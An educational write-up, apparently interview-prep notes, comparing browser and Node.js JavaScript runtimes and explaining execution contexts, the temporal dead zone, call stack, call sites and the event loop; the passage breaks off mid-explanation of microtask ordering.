JavaScript is one language — but it **behaves very differently** depending on *where* it runs.
The **browser** and **Node.js** are two separate **JavaScript runtimes**, each with their own **APIs**, **event loops**, and **execution models**.

Let’s break this down layer by layer — from architecture, global objects, and APIs, to module systems, event loops, and performance behaviors.
This is a **core interview topic** for senior JS/Fullstack roles.

---

## 🧩 1. The Core Idea

| Concept     | Browser                                                    | Node.js                                 |
| ----------- | ---------------------------------------------------------- | --------------------------------------- |
| Purpose     | Runs JS in web pages (client-side)                         | Runs JS on servers or CLI (server-side) |
| Runtime     | Web APIs + JS engine                                       | Node APIs + JS engine                   |
| JS Engine   | V8 (Chrome, Edge), SpiderMonkey (Firefox), WebKit (Safari) | V8 (same as Chrome)                     |
| Environment | Window/Document/CSSOM                                      | File system, OS, network, process       |
| Entry point | `<script>` tags                                            | `.js` files executed via `node` command |

Both use **V8** (in most cases), but the **runtime environment** completely changes what global APIs exist.

---

## 🧠 2. Architecture Breakdown

### 🧱 Browser Runtime

```
+-------------------------------+
|  Web APIs (DOM, Fetch, etc.)  |
|-------------------------------|
|        JavaScript Engine      |  ← (V8 / SpiderMonkey)
|-------------------------------|
|            OS Layer           |
+-------------------------------+
```

### ⚙️ Node.js Runtime

```
+------------------------------------+
|   Node APIs (fs, http, os, path)   |
|------------------------------------|
|          libuv (Event loop)        |
|------------------------------------|
|           JavaScript Engine        |
|------------------------------------|
|               OS Layer             |
+------------------------------------+
```

* Browser → optimized for UI rendering and event-driven user interaction.
* Node → optimized for I/O, networking, and backend operations.

---

## ⚙️ 3. Global Objects

| Concept                             | Browser                          | Node.js                         |
| ----------------------------------- | -------------------------------- | ------------------------------- |
| Global object                       | `window`                         | `global`                        |
| GlobalThis alias                    | `globalThis` (both environments) |                                 |
| Top-level scope                     | Each `<script>` has its own      | Module scope                    |
| CommonJS `require`                  | ❌ Not available                  | ✅ Native                        |
| `document`, `navigator`, `location` | ✅                                | ❌                               |
| `process`, `__dirname`, `module`    | ❌                                | ✅                               |
| `console`                           | ✅                                | ✅ (but implemented differently) |

### Example:

```js
console.log(globalThis === window) // ✅ in browser
console.log(globalThis === global) // ✅ in Node
```

---

## ⚙️ 4. Environment APIs

| Category     | Browser APIs                                              | Node.js APIs                                |
| ------------ | --------------------------------------------------------- | ------------------------------------------- |
| DOM & UI     | `document`, `Element`, `window`, `canvas`, `localStorage` | ❌                                           |
| Network      | `fetch`, `WebSocket`, `XMLHttpRequest`                    | `http`, `https`, `net`, `dns`               |
| File System  | ❌ (sandboxed)                                             | `fs`, `path`, `stream`                      |
| Process & OS | ❌                                                         | `process`, `os`, `cluster`, `child_process` |
| Timers       | `setTimeout`, `setInterval`                               | Same (via libuv)                            |
| Workers      | `Web Workers`                                             | `Worker Threads`, `child_process`           |
| Storage      | `localStorage`, `IndexedDB`, `cookies`                    | `fs`, DB connectors                         |
| Events       | DOM Events                                                | EventEmitter class                          |
| Security     | CSP, sandboxed                                            | Full system access                          |

---

## ⚙️ 5. Module Systems

### Browser

* Traditionally used **scripts** via `<script>` tag.
* Modern browsers support **ES Modules** natively.

```js
// index.html
<script type="module" src="main.js"></script>
```

```js
// main.js
import { greet } from './utils.js'
```

### Node.js

* Initially used **CommonJS** (`require`, `module.exports`).
* Now supports **ES Modules** (via `.mjs` or `"type": "module"` in package.json).

```js
// CommonJS
const fs = require('fs')

// ES Module
import fs from 'fs'
```

| Feature        | Browser      | Node                 |
| -------------- | ------------ | -------------------- |
| CommonJS       | ❌            | ✅                    |
| ES Modules     | ✅            | ✅                    |
| Dynamic Import | ✅            | ✅ (`await import()`) |
| Module Scope   | Script-level | File-level           |

---

## ⚙️ 6. Event Loop — Subtle Differences

Both use **event loops**, but Node’s version is based on **libuv**, with extra phases for I/O and timers.

### 🧠 Browser Event Loop:

```
Script Execution → Microtasks (Promises) → Render → Next Task
```

### ⚙️ Node.js Event Loop:

```
Timers → I/O Callbacks → Idle → Poll → Check → Close
  ↑                                  ↓
   ↳ Microtasks run between phases (Promises, nextTick)
```

### Difference Example:

```js
setTimeout(() => console.log('timeout'), 0)
Promise.resolve().then(() => console.log('microtask'))
process.nextTick(() => console.log('nextTick'))
```

Output in Node:

```
nextTick
microtask
timeout
```

Output in Browser:

```
microtask
timeout
```

💡 Node adds **`process.nextTick()`** microtask queue with **higher priority** than Promises.

---

## ⚙️ 7. I/O Model

| Concept      | Browser                | Node                 |
| ------------ | ---------------------- | -------------------- |
| File Access  | ❌ sandboxed            | ✅ via `fs`           |
| Network      | Fetch API, WebSockets  | TCP, HTTP, UDP, TLS  |
| Streams      | ReadableStream (fetch) | Native streams API   |
| Thread Pool  | Web Workers            | libuv worker threads |
| Blocking I/O | ❌                      | ❌ (async by default) |

Node’s **libuv** library gives non-blocking I/O using an internal thread pool.

---

## ⚙️ 8. Execution Context

| Aspect                | Browser              | Node                     |
| --------------------- | -------------------- | ------------------------ |
| Top-level scope       | `window` global      | Module-scope (isolated)  |
| `this` at top level   | `window`             | `{}` (module object)     |
| Global vars attach to | `window`             | Not attached to `global` |
| Script execution      | Inline or module tag | Run file via CLI         |

Example:

```js
// In Browser
var a = 10
console.log(window.a) // 10

// In Node
var a = 10
console.log(global.a) // undefined
```

---

## ⚙️ 9. Security Model

| Feature            | Browser                 | Node                  |
| ------------------ | ----------------------- | --------------------- |
| File system access | ❌ (sandboxed)           | ✅ Full access         |
| Network access     | ✅ Limited (same-origin) | ✅ Full (no CORS)      |
| Process spawning   | ❌                       | ✅ via `child_process` |
| Crypto             | ✅ via WebCrypto         | ✅ via `crypto`        |
| Isolation          | Origin-based            | Process-based         |

The **browser sandbox** protects users;
Node assumes **developer trust** (server environment).

---

## ⚙️ 10. Build & Packaging Tools

| Purpose         | Browser                       | Node                  |
| --------------- | ----------------------------- | --------------------- |
| Bundlers        | Webpack, Rollup, Parcel, Vite | Rare (raw Node files) |
| Transpilers     | Babel, SWC                    | Same                  |
| Minification    | Terser, UglifyJS              | Sometimes             |
| Dependency Mgmt | import maps, CDN              | npm, pnpm, yarn       |

---

## ⚙️ 11. Networking APIs

### Browser

```js
fetch('/api/data')
  .then(res => res.json())
```

### Node.js

```js
import https from 'https'
https.get('https://api.example.com', res => {
  // stream-based
})
```

✅ Node can open raw TCP sockets.
❌ Browser cannot (due to security model).

---

## ⚙️ 12. Storage Options

| Type       | Browser                                 | Node                 |
| ---------- | --------------------------------------- | -------------------- |
| In-memory  | Variables                               | Variables            |
| Persistent | localStorage, sessionStorage, IndexedDB | Filesystem, DB       |
| Cache      | Cache API                               | Local disk           |
| Cookies    | Document cookie                         | None (use libraries) |

---

## ⚙️ 13. Performance

| Aspect          | Browser                | Node                                  |
| --------------- | ---------------------- | ------------------------------------- |
| Startup time    | Fast for small scripts | Slower (module resolution, env setup) |
| Memory          | Per-tab                | Shared per-process                    |
| Event loop      | Single per tab         | One per process/thread                |
| Parallelization | Web Workers            | Worker Threads, Cluster               |
| Rendering       | Yes (DOM, CSSOM)       | No                                    |

---

## ⚙️ 14. Debugging & Dev Tools

| Feature               | Browser           | Node               |
| --------------------- | ----------------- | ------------------ |
| Console               | Chrome DevTools   | `node --inspect`   |
| Network tab           | ✅                 | ❌                  |
| Performance profiling | ✅                 | ✅ (Node Inspector) |
| Source maps           | ✅                 | ✅                  |
| Hot reload            | Vite, Webpack HMR | Nodemon, PM2       |

---

## ⚙️ 15. Timers Implementation

Both have `setTimeout` and `setInterval`,
but Node’s are implemented via **libuv timers**, not Web APIs.

In Node:

```js
console.log(global.setTimeout === setTimeout) // true
```

Timers in Node are managed in the **“Timers phase”** of its event loop.

---

## ⚙️ 16. Common Pitfalls (Interview Traps)

| Trap                            | Explanation                               |
| ------------------------------- | ----------------------------------------- |
| `this` !== `global`             | In Node, top-level `this` is `{}`         |
| No `window` in Node             | Causes runtime ReferenceError             |
| Node doesn’t have DOM           | You can’t use `document`, `querySelector` |
| `alert()` undefined             | Browser-only                              |
| CORS errors                     | Browser-only security feature             |
| `fetch` in Node?                | Native from Node 18+, not before          |
| `process.nextTick` only in Node | Microtask specific to Node                |
| `import.meta.url`               | Works in both (ESM only)                  |

---

## ⚙️ 17. Example — Same Code, Different Results

```js
console.log(this)
console.log(typeof document)
console.log(typeof process)
```

| Runtime     | Output                                      |
| ----------- | ------------------------------------------- |
| **Browser** | `Window {...}` / `"object"` / `"undefined"` |
| **Node**    | `{}` / `"undefined"` / `"object"`           |

---

## ⚙️ 18. Use Cases

| Environment           | Best For                              |
| --------------------- | ------------------------------------- |
| **Browser**           | UI rendering, DOM manipulation, UX    |
| **Node.js**           | API servers, CLI tools, microservices |
| **Both (isomorphic)** | Universal JS apps (Next.js, Remix)    |

---

## ⚙️ 19. Quick Visual Summary

```
+----------------------+----------------------+
|        Browser       |        Node.js       |
+----------------------+----------------------+
| Has DOM, CSSOM       | Has FS, OS, NET APIs |
| Sandboxed environment| Full system access   |
| Uses Web APIs        | Uses libuv APIs      |
| Global: window       | Global: global       |
| Runs per tab         | Runs per process     |
| Secure, restricted   | Powerful, unrestricted |
| No file access       | Full file access     |
| No TCP/UDP access    | Has TCP/UDP sockets  |
| Rendering engine     | No rendering engine  |
+----------------------+----------------------+
```

---

## ⚙️ 20. Rapid Fire (Interview Mode)

| Question                               | Answer                                |
| -------------------------------------- | ------------------------------------- |
| Does Node have `window`?               | No                                    |
| Does browser have `process`?           | No                                    |
| CommonJS or ESM default in Node?       | CommonJS (ESM optional)               |
| Does Node have DOM?                    | No                                    |
| Does browser have filesystem API?      | No                                    |
| `fetch` in Node?                       | Yes (v18+)                            |
| Where does `console.log` run?          | On stdout (Node) / DevTools (Browser) |
| What runs faster — `for` or `forEach`? | Same engine-dependent                 |
| Can browser spawn OS process?          | No                                    |
| Which uses libuv?                      | Node.js                               |
| Where do Promises resolve?             | Microtask queue (both)                |
| Are event loops identical?             | No — Node’s has more phases           |
| Does browser have `require()`?         | No                                    |
| Does Node support top-level `await`?   | Yes, in ESM only                      |
| Which uses V8?                         | Both (Chrome, Node)                   |

---

## ⚡ 21. Final Takeaway

✅ Browser = **client-side sandbox** for UI, DOM, and network calls
✅ Node.js = **server-side runtime** for filesystem, network, and backend logic
✅ Same **language (JS)** → different **runtime APIs**
✅ Event loops differ due to **libuv vs Web APIs**
✅ Module systems differ (**CommonJS vs ESM**)
✅ Only Node has **filesystem + process-level access**

**Rule of Thumb:**

> “The browser runs JS to control pixels.
> Node runs JS to control hardware.”

---




---

# ** Execution Context, Lexical Environment, TDZ & Call Stack**

---

## **1️⃣ The Core Concept: Execution Context (EC)**

An **Execution Context** is the internal structure the JS engine creates whenever it runs any code.
It defines **where** and **how** that code executes — including what variables exist and how `this` behaves.

There are three main types:

| Type            | Created When                      |
| --------------- | --------------------------------- |
| **Global EC**   | When the JS file starts executing |
| **Function EC** | When a function is invoked        |
| **Eval EC**     | Rare — for `eval()` code          |

---

### **Each Execution Context has 3 parts**

1. **Variable Environment (VE)**
   Stores variables declared with `var`, plus function declarations.
   Values assigned during *execution phase*.

2. **Lexical Environment (LE)**
   Stores variables declared with `let` and `const`,
   along with their *lexical scope chain reference* (outer environment reference).

3. **This Binding**
   Defines the value of `this` for that context (depends on how the function was called).

---

### **Phases in Context Creation**

When JS executes a script or function:

1. **Creation Phase**

   * Create execution context object.
   * Create Variable Environment & Lexical Environment.
   * Allocate memory for `var`, `let`, `const`, and function declarations.
   * Initialize:

     * `var` → `undefined`
     * `let` / `const` → **uninitialized (TDZ)**
     * functions → full definition hoisted
   * Determine value of `this`.

2. **Execution Phase**

   * Execute code line by line.
   * Assign actual values.
   * Resolve references through scope chain.

---

## **2️⃣ The Lexical Environment (LE)**

A **Lexical Environment** is a map of identifiers (variables/functions) to their values **plus** a reference to its **outer environment**.

### **Structure**

```
LexicalEnvironment = {
  EnvironmentRecord: { key: value },
  OuterEnvironmentReference: <link>
}
```

### **Outer Environment Reference**

It points to the **parent lexical scope** where the function or block was defined (not called).

That’s why JS is **lexically scoped** — scope is based on where code is *written*, not where it’s *called*.

---

### **Example**

```js
let a = 10;
function outer() {
  let b = 20;
  function inner() {
    let c = 30;
    console.log(a, b, c);
  }
  inner();
}
outer();
```

### **Lexical Chain**

```
Global LE
 ├─ a = 10
 └─ outer() reference
     ↓
outer LE
 ├─ b = 20
 └─ inner() reference
     ↓
inner LE
 ├─ c = 30
 └─ Outer reference → outer LE → global LE
```

✅ That’s how inner functions access outer variables = **Closure**.

---

## **3️⃣ Temporal Dead Zone (TDZ)**

TDZ is the period between:

* When a variable is hoisted (memory allocated but not initialized)
* And when it’s actually initialized in code

### **TDZ Behavior**

```js
console.log(x); // ❌ ReferenceError
let x = 10;
```

* `x` exists in the Lexical Environment, but it’s **uninitialized** until the line `let x = 10`.
* Accessing it earlier → **ReferenceError (TDZ)**.

### **Why TDZ Exists**

To prevent accidental access of uninitialized variables.
It ensures `let` and `const` behave predictably.

---

### **TDZ vs Hoisting Comparison**

| Variable             | Hoisted | Initialized         | TDZ exists |
| -------------------- | ------- | ------------------- | ---------- |
| `var`                | ✅ Yes   | `undefined`         | ❌ No       |
| `let`                | ✅ Yes   | ❌ (uninitialized)   | ✅ Yes      |
| `const`              | ✅ Yes   | ❌ (uninitialized)   | ✅ Yes      |
| Function Declaration | ✅ Yes   | ✅ fully initialized | ❌ No       |

---

## **4️⃣ Global Execution Context (GEC)**

Created once — when your JS file starts executing.

**Contains:**

* Global object (`window` in browsers, `global` in Node)
* `this` binding (points to global object in non-strict mode)
* Memory for all global variables and functions

```
Global EC:
 ├─ Variable Environment
 │    var a = undefined
 │    function f() {…}
 ├─ Lexical Environment
 │    let b (TDZ)
 │    const c (TDZ)
 └─ this = window/global
```

---

## **5️⃣ Function Execution Context (FEC)**

Created every time a function is **invoked**.

Example:

```js
function add(x, y) {
  let sum = x + y;
  return sum;
}
add(5, 10);
```

Execution Flow:

1. Create new FEC.
2. Store `arguments` object.
3. Allocate memory for local variables (`x`, `y`, `sum`).
4. Execute function body.

✅ Each function call gets its **own** Execution Context.

---

## **6️⃣ Call Stack — The Engine’s Execution Manager**

The **Call Stack** (Execution Stack) keeps track of which function is currently executing.

It’s a **LIFO (Last-In, First-Out)** structure.

### **Example**

```js
function a() {
  b();
}
function b() {
  c();
}
function c() {
  console.log('done');
}
a();
```

### **Step-by-Step Stack**

| Step                     | Call Stack Top → Bottom          |
| ------------------------ | -------------------------------- |
| Start                    | `Global EC`                      |
| Call `a()`               | `a()` → `Global`                 |
| Inside `a()`, call `b()` | `b()` → `a()` → `Global`         |
| Inside `b()`, call `c()` | `c()` → `b()` → `a()` → `Global` |
| `c()` finishes           | pop `c()`                        |
| `b()` finishes           | pop `b()`                        |
| `a()` finishes           | pop `a()`                        |
| End                      | only `Global EC` remains         |

---

## **7️⃣ Execution Flow Visualization**

```
          +-----------------------+
          |   Global Execution    |
          |     Context (GEC)     |
          +-----------------------+
                    ↓
             [Call Stack Push]

          +-----------------------+
          |  Function Execution   |
          |     Context (FEC)     |
          +-----------------------+
                    ↓
             [Call Stack Push]

          ...
          (nested calls)

          +-----------------------+
          |   Function Returns    |
          +-----------------------+
                    ↑
             [Call Stack Pop]
```

---

## **8️⃣ Closures & Lexical Scope Interaction**

Closures rely on the **lexical environment chain**.
Even when an outer function is done executing,
its Lexical Environment remains alive if any inner function still references it.

```js
function outer() {
  let counter = 0;
  return function inner() {
    counter++;
    return counter;
  };
}
const fn = outer();
fn(); // 1
fn(); // 2
```

✅ The `outer()` environment remains in memory → closure keeps it **reachable**.
That’s also why **closures can cause memory leaks** if not managed.

---

## **9️⃣ Arrow Functions in Context**

Arrow functions **do not create their own `this` binding** or `arguments` object.
They inherit both from the surrounding lexical environment.

```js
function outer() {
  console.log(this); // { name: "obj" }
  const arrow = () => console.log(this);
  arrow();
}
outer.call({ name: "obj" });
```

✅ `this` in arrow function → same as `outer()`’s `this`.

---

## **🔟 Key Internal Links Between Concepts**

| Concept             | Depends On          | Description                           |
| ------------------- | ------------------- | ------------------------------------- |
| Execution Context   | Lexical Environment | Uses it to store variables/scope      |
| Lexical Environment | Scope Chain         | Each environment points to its parent |
| TDZ                 | Lexical Environment | Uninitialized `let`/`const`           |
| Call Stack          | Execution Context   | Manages order of execution            |
| Closure             | Lexical Scope Chain | Keeps parent environment alive        |

---

## **11️⃣ Example — Full Execution Trace**

```js
let x = 10;
function foo(a) {
  let b = 20;
  function bar(c) {
    return x + a + b + c;
  }
  return bar;
}
const baz = foo(30);
console.log(baz(40));
```

### **Step-by-Step**

**1. Global EC Created**

```
x = undefined (TDZ done)
foo = function
baz = undefined (TDZ)
```

**2. Execution**

* x = 10
* foo defined

**3. foo(30) invoked**

* new FEC created

  * `a = 30`
  * `b = 20`
  * defines `bar`
* returns reference to `bar` (closure formed)

**4. baz(40) invoked**

* new FEC for `bar`

  * `c = 40`
  * has access to `foo`’s environment (`a`, `b`) + global (`x`)
* computes `10 + 30 + 20 + 40 = 100`

✅ Output: **100**

**Lexical Chain at that moment:**

```
bar → foo → global
```

---

## **12️⃣ Execution Context & Scope Diagram**

```
Global EC
│
├── Lexical Env { x: 10, foo: <fn> }
│
│   foo() EC
│   ├── Lexical Env { a: 30, b: 20, bar: <fn> }
│   │
│   │   bar() EC
│   │   ├── Lexical Env { c: 40 }
│   │   └── Outer: foo() EC
│   │
│   └── Outer: Global EC
│
└── this = globalThis
```

---

## **13️⃣ Interview Summary**

> “JavaScript code executes inside Execution Contexts.
> Each context has a Lexical Environment that holds variables and a reference to its parent scope.
> `let` and `const` live in the Temporal Dead Zone until initialized.
> The Call Stack tracks active contexts (LIFO).
> Closures happen when inner functions retain access to outer Lexical Environments even after those contexts are done executing.”

---

## **14️⃣ Rapid-Fire Q/A**

| Question                                  | Answer                                           |
| ----------------------------------------- | ------------------------------------------------ |
| When is a new execution context created?  | On every function invocation or global start     |
| What are the 3 parts of EC?               | Variable Env, Lexical Env, this Binding          |
| What is the outer environment reference?  | Link to parent scope                             |
| What triggers TDZ?                        | Accessing `let` or `const` before initialization |
| Do arrow functions have their own `this`? | No, they inherit it lexically                    |
| Where are closures stored?                | In the function’s internal `[[Environment]]`     |
| Is TDZ at runtime or compile time?        | Runtime (during creation phase before execution) |
| What manages execution order?             | The Call Stack                                   |
| Why can closures cause memory leaks?      | They keep parent variables reachable             |
| Is `var` block-scoped?                    | No, function-scoped                              |

---

## **15️⃣ Mnemonics**

* **Execution Context:** “Where your code runs.”
* **Lexical Environment:** “Where your variables live.”
* **TDZ:** “Declared but uninitialized → hands off.”
* **Call Stack:** “The order keeper.”

---

## **16️⃣ Summary Diagram**

```
          +-----------------------------+
          |      Call Stack (LIFO)      |
          |-----------------------------|
          |   inner() Execution Context |
          |   outer() Execution Context |
          |   Global Execution Context  |
          +-----------------------------+

Each EC → {
  Lexical Environment: { vars, funcs },
  Outer Reference: parent scope,
  this: binding
}
```

---




---

# ** Call Stack & Call Site**

---

## **1️⃣ What is the Call Stack**

The **Call Stack** is the **execution backbone** of JavaScript.
It’s a **LIFO (Last-In, First-Out)** stack that keeps track of **where the engine currently is** in your code.

Every time a function is **invoked**, a new **Execution Context** is created and **pushed** onto the stack.
When the function finishes, its context is **popped** off.

---

### **Stack Flow Example**

```js
function first() {
  second();
}
function second() {
  third();
}
function third() {
  console.log("done");
}
first();
```

### **Step-by-Step Call Stack**

| Step | Call Stack (top → bottom)                       | Description                    |
| ---- | ----------------------------------------------- | ------------------------------ |
| 1    | `Global()`                                      | global execution context       |
| 2    | `first()` → `Global()`                          | `first()` called               |
| 3    | `second()` → `first()` → `Global()`             | `second()` called inside first |
| 4    | `third()` → `second()` → `first()` → `Global()` | `third()` called inside second |
| 5    | `third()` finishes → pop it                     |                                |
| 6    | `second()` finishes → pop it                    |                                |
| 7    | `first()` finishes → pop it                     |                                |
| 8    | only `Global()` remains                         | execution complete             |

✅ **Always LIFO:** last function called is first to complete.

---

## **2️⃣ What Happens Internally**

Each stack frame (Execution Context) holds:

* Local variables
* Arguments
* Function declarations
* Reference to its outer lexical environment

When a function returns:

* Its stack frame is destroyed
* Memory is freed (unless referenced by closures)

---

### **Visual**

```
|------------------------|
| third() Execution Ctx  | ← top (currently running)
|------------------------|
| second() Execution Ctx |
|------------------------|
| first() Execution Ctx  |
|------------------------|
| Global Execution Ctx   |
|------------------------|
```

When `third()` returns, it’s popped off. Stack unwinds upward.

---

## **3️⃣ The Global Context Always at the Base**

When the JS engine starts:

1. Creates **Global Execution Context**
2. Pushes it to the stack
3. Executes top to bottom

When everything finishes:

* Global EC remains until program ends (page unload or process exit).

---

## **4️⃣ Stack Overflow**

Too many nested calls → **stack overflow** (memory exhausted).

```js
function recurse() {
  recurse();
}
recurse(); // ❌ RangeError: Maximum call stack size exceeded
```

Each call pushes a new frame; since none ever return, stack never pops → overflow.

---

## **5️⃣ How Errors Trace the Stack**

Every thrown error carries a **stack trace** showing function call order.

```js
function a() { b(); }
function b() { c(); }
function c() { throw new Error("Crash"); }
a();
```

Console output:

```
Error: Crash
    at c (<anonymous>:3:11)
    at b (<anonymous>:2:11)
    at a (<anonymous>:1:11)
    at <anonymous>:4:1
```

✅ Each “at …” line is a **call site**.
✅ The order reflects the **call stack** from bottom to top.

---

# **6️⃣ What is a Call Site**

A **Call Site** is the **location and context in code** where a function is **invoked** —
the exact *“how and from where”* of a function call.

The call site decides:

* **Which function is called**
* **How `this` is bound**
* **How the call appears in stack traces**

---

### **Example**

```js
function greet() {
  console.log(this.name);
}
const user = { name: "Arjun", greet };
user.greet(); // <-- call site
```

✅ The call site is `user.greet()`.
That context (`user`) determines `this = user`.

If you do:

```js
const fn = user.greet;
fn(); // <-- new call site
```

Now `this = undefined` (in strict mode) or `window` (non-strict).

**→ Same function, different call site = different behavior.**

---

## **7️⃣ Call Site Determines `this` Binding**

| Call Type        | Call Site Example                  | `this` value                                     |
| ---------------- | ---------------------------------- | ------------------------------------------------ |
| Function call    | `foo()`                            | `undefined` (strict) / `globalThis` (non-strict) |
| Method call      | `obj.foo()`                        | `obj`                                            |
| Constructor call | `new Foo()`                        | newly created instance                           |
| Explicit call    | `foo.call(ctx)` / `foo.apply(ctx)` | `ctx`                                            |
| Arrow function   | Inherits `this` from outer scope   | outer `this`                                     |
| Bound function   | `foo.bind(ctx)`                    | always `ctx`                                     |

---

## **8️⃣ The Subtle Part — Nested Call Sites**

```js
function say() { console.log(this.msg); }
const A = { msg: "A", say };
const B = { msg: "B" };

A.say();        // "A"
(B.say = A.say)(); // ❌ undefined in strict mode
```

✅ The *call site* for the second call is the **result of an assignment expression**,
not `B.something`, so `this` is **lost**.

JS determines `this` from **the immediate call expression**.

---

## **9️⃣ Call Stack + Call Site Together**

Let’s combine both:

```js
function one() {
  two();
}
function two() {
  three();
}
function three() {
  console.log(this);
}
one();
```

### **Call Stack Trace**

```
three()
two()
one()
Global()
```

### **Call Site Context**

* `one()` — called from global
* `two()` — called inside `one`
* `three()` — called inside `two`

✅ The `this` inside each depends on **its own call site**,
not where the function is *defined* or *stacked*.

---

## **🔟 Anonymous vs Named Call Sites**

Anonymous functions make debugging hellish because stack traces can’t show who called what.

```js
setTimeout(() => {
  console.log("tick");
}, 1000);
```

Stack trace:

```
at <anonymous>:1:1
```

✅ Always name functions when debugging complex async logic.

---

## **11️⃣ Async Calls and the Stack Reset**

Async calls (setTimeout, Promises, async/await)
don’t keep stack continuity — they schedule new **tasks** or **microtasks**.

```js
function main() {
  setTimeout(task, 0);
}
function task() {
  console.log("async run");
}
main();
```

### Stack Flow

```
main() pushed
 → executes setTimeout()
 → main() popped (done)
 → later: callback task() pushed as new stack frame
```

✅ Async calls don’t preserve previous stack —
they start fresh on the next event loop tick.

---

## **12️⃣ Call Site vs Definition Site (Lexical Scope)**

| Concept    | Definition Site                  | Call Site                     |
| ---------- | -------------------------------- | ----------------------------- |
| Purpose    | Decides variable scope (lexical) | Decides `this` binding        |
| Determined | At function creation             | At function invocation        |
| Affects    | Closures, variable lookup        | Context (`this`), stack trace |
| Example    | where function is **defined**    | where function is **called**  |

---

## **13️⃣ Visual: Full Call Stack + Call Site Model**

```
+------------------------------------------+
|           Call Stack (LIFO)              |
|------------------------------------------|
|  say()  ← current execution              |
|  run()                                  |
|  Global()                               |
+------------------------------------------+

Each function call pushed here.

--------------------------------------------

+------------------------------------------+
|            Call Sites                    |
|------------------------------------------|
|  user.run()   → this = user              |
|  run()        → this = global/undefined  |
|  new Run()    → this = new instance      |
|  run.call(ctx) → this = ctx              |
+------------------------------------------+
```

---

## **14️⃣ Rapid-Fire Q/A**

| Question                                   | Answer                                                  |
| ------------------------------------------ | ------------------------------------------------------- |
| What’s a call stack?                       | LIFO structure storing active function contexts         |
| What’s a call site?                        | The exact place and context where a function is invoked |
| Who decides `this`?                        | The call site (not where function is defined)           |
| When is a function popped off?             | When it finishes executing or returns                   |
| What causes stack overflow?                | Infinite recursion or deep nested calls                 |
| Are async callbacks in same stack?         | No — they execute in a new stack later                  |
| What’s in a stack trace?                   | Sequence of call sites                                  |
| Why can `this` become undefined?           | Because of losing object reference at call site         |
| Does arrow function have call site `this`? | No — inherits from lexical scope                        |
| What persists longer, stack or heap?       | Heap (stack frames die on return)                       |

---

## **15️⃣ Interview Definition**

> “The call stack tracks the order of function execution — last-in, first-out.
> Each function call pushes a new execution context and pops it when done.
> The call site is the location where the function is invoked, and it determines `this` binding and stack trace.
> Lexical scope is about where a function is written; call site is about how it’s called.”

---

## **16️⃣ Debugging Tip**

When debugging:

* Use `console.trace()` inside a function to print the current stack.
* Check `Error().stack` to see all call sites leading to that function.

---

## **17️⃣ Summary Table**

| Concept        | Definition                              | Controls        | Determined By           | Example              |
| -------------- | --------------------------------------- | --------------- | ----------------------- | -------------------- |
| **Call Stack** | Tracks nested execution contexts (LIFO) | Execution order | Runtime                 | `f1 → f2 → f3`       |
| **Call Site**  | Location & syntax of invocation         | `this` binding  | How function was called | `obj.fn()` vs `fn()` |

---

## **18️⃣ Summary Diagram**

```
             [Call Stack]
 ┌─────────────────────────────┐
 │ top →   foo()               │
 │          bar()              │
 │          global()           │
 └─────────────────────────────┘

             [Call Sites]
 global() → foo()   → bar()

  this binding:
   - global() → globalThis
   - foo() → undefined (strict)
   - bar() → object (if obj.bar())
```

---
























Good — this is the **final layer** that ties everything together:
**Call Stack + Microtask Queue + Macrotask Queue + Event Loop + Async flow.**
Once you get this, you understand *exactly how JS runs* — every async bug, timing issue, and “why my log prints later” moment.

Let’s break it like an engineer, not a blogger.

---

# **Rule 17 — Event Loop, Microtasks, Macrotasks, and Async Execution Model**

---

## **1️⃣ JavaScript Engine Reality Check**

JS is **single-threaded** —
only one thing runs at a time.

But it appears concurrent thanks to:

* **Call Stack** (synchronous code)
* **Event Loop**
* **Task Queues** (micro & macro)
* **Web APIs / Node APIs**

The engine runs code on one thread;
everything async (timers, I/O, promises) is handled by **the environment** (browser/Node),
then queued back to the engine.

---

## **2️⃣ The Core Flow**

```
1. JS executes synchronous code (Call Stack)
2. Async tasks are delegated to environment (Timers, Fetch, etc.)
3. When done, environment pushes callbacks to Task Queues
4. Event Loop monitors:
      - If Call Stack empty → pulls next task from queue
5. Executes queued tasks
6. Repeats forever
```

✅ The Event Loop’s only job:
**Keep checking** → *Is the call stack empty?*
If yes → *Take next callback from the queue and run it.*

---

## **3️⃣ The Three Major Components**

| Component         | Role                                            |
| ----------------- | ----------------------------------------------- |
| **Call Stack**    | Runs currently executing functions              |
| **Web/Node APIs** | Handle async operations (timers, I/O, promises) |
| **Task Queues**   | Store callbacks to run after stack empties      |

---

## **4️⃣ Task Queues (Two Levels)**

There are **two kinds of queues**:

| Queue               | Alias      | Examples                                                                  | Priority   |
| ------------------- | ---------- | ------------------------------------------------------------------------- | ---------- |
| **Macrotask Queue** | Task Queue | `setTimeout`, `setInterval`, `setImmediate` (Node), `I/O`, `UI rendering` | Lower      |
| **Microtask Queue** | Job Queue  | `Promise.then`, `await`, `queueMicrotask`, `process.nextTick` (Node)      | **Higher** |

---

## **5️⃣ Execution Priority Order**

```
Call Stack (sync code)
   ↓
Microtask Queue (Promises)
   ↓
Macrotask Queue (Timers, I/O)
```

✅ Event Loop rule:
After every **macrotask**, JS engine:

1. Executes all **microtasks** (till queue empty)
2. Then moves to next **macrotask**

---

## **6️⃣ Step-by-Step Example**

```js
console.log("A");

setTimeout(() => console.log("B"), 0);

Promise.resolve().then(() => console.log("C"));

console.log("D");
```

### **Execution Flow**

| Step | Stack                            | Queue                                | Output |
| ---- | -------------------------------- | ------------------------------------ | ------ |
| 1    | `console.log("A")`               |                                      | A      |
| 2    | `setTimeout(...)`                | Timer → callback scheduled           |        |
| 3    | `Promise.then(...)`              | adds callback to **microtask queue** |        |
| 4    | `console.log("D")`               |                                      | D      |
| 5    | Stack empty → **microtasks run** | “C” executes                         | C      |
| 6    | Then **macrotasks**              | Timer callback “B” executes          | B      |

✅ Final Output:
**A → D → C → B**

---

## **7️⃣ Visual Timeline**

```
        ┌──────────────────────────────────────────┐
        │                CALL STACK                │
        │   console.log("A")                       │
        │   setTimeout()                           │
        │   Promise.then()                         │
        │   console.log("D")                       │
        └──────────────────────────────────────────┘
                         ↓
               (stack empty)
                         ↓
        ┌──────────────────────────────────────────┐
        │           MICROTASK QUEUE                │
        │   Promise callback → "C"                 │
        └──────────────────────────────────────────┘
                         ↓
        ┌──────────────────────────────────────────┐
        │            MACROTASK QUEUE               │
        │   setTimeout callback → "B"              │
        └──────────────────────────────────────────┘
```

✅ Microtasks flush **before** the next macrotask begins.

---

## **8️⃣ Real-World Async Chain Example**

```js
console.log("1");

setTimeout(() => console.log("2"), 0);

Promise.resolve()
  .then(() => console.log("3"))
  .then(() => console.log("4"));

console.log("5");
```

Execution timeline:

```
1 → 5 → 3 → 4 → 2
```

**Why:**
